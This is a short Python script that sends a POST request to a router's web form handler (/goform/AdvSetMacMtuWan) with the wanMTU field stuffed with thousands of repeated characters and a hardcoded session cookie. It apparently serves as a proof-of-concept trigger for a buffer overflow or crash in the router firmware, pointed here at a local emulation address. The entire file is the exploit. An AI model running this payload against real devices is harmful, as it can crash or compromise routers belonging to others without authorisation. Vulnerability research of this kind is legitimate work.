import requests, sys
n = int(sys.argv[1]) if len(sys.argv) > 1 else 5000
data = {
 'SET': 'erger', 'wanMTU': 'w'*n,
 'wanSpeed': '200', 'wanSpeed2': '300',
 'cloneType': 't', 'cloneType2': 'tt',
 'mac': '192.168.2.3', 'mac2': '192.168.3.4',
 'wan': '1', 'wanIndex': '0', 'wanId': '0', 'wans.flag': '1',
}
h = {'Cookie': 'password=452b97084f53fd461f33687a27a21f4dpxatgb',
     'Referer': 'http://192.168.0.1/wan.asp', 'User-Agent': 'Mozilla/5.0'}
try:
    r = requests.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, headers=h, timeout=8)
    print(n, r.status_code, r.text[:200])
except Exception as e:
    print(n, type(e).__name__, e)
